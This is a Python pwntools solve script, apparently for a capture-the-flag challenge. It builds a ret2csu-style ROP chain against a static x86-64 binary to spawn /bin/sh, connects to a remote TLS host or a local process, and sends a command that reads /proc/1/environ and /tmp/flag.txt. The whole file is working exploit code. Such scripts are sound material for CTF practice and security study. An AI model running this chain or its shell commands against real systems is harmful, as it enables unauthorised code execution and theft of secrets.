#!/usr/bin/env python3
# ret2csu-ish : static no-PIE x86-64 ROP -> execve("/bin/sh")
# local : python3 solve.py
# remote: python3 solve.py 13.37.197.230 1337 iiiatph56pvf7o7z.t.ctf.tg   (TLS+SNI)
import sys, time
from pwn import *
context.arch = 'amd64'

CSU_POP, MARSHAL, SYSCALL_RET = 0x401960, 0x401970, 0x401980
POP_RAX, WRITE_GADG, SCRATCH  = 0x4282eb, 0x4595f3, 0x4acb20
PAD   = 88
BINSH = u64(b"/bin/sh\x00")

def build_chain():
    r  = p64(CSU_POP) + p64(0)*3 + p64(SCRATCH)+p64(0)+p64(BINSH)
    r += p64(MARSHAL) + p64(WRITE_GADG)
    r += p64(CSU_POP) + p64(0)*3 + p64(SCRATCH)+p64(0)+p64(0)
    r += p64(MARSHAL) + p64(POP_RAX) + p64(59) + p64(SYSCALL_RET)
    return r

def exploit(io):
    io.recvuntil(b"landing key: 0x"); k = int(io.recvn(2), 16)
    log.info("K = 0x%02x" % k)
    payload = b"A"*PAD + build_chain()
    io.recvuntil(b"payload>")
    io.send(bytes((b - k) & 0xff for b in payload))
    time.sleep(0.8)
    io.sendline(b'cat /proc/1/environ | tr "\\0" "\\n" | grep ^FLAG=; cat /tmp/flag.txt')
    io.interactive()

if __name__ == "__main__":
    if len(sys.argv) >= 3:
        io = remote(sys.argv[1], int(sys.argv[2]), ssl=True,
                    sni=sys.argv[3] if len(sys.argv) > 3 else sys.argv[1])
    else:
        io = process("./files/chall")
    exploit(io)
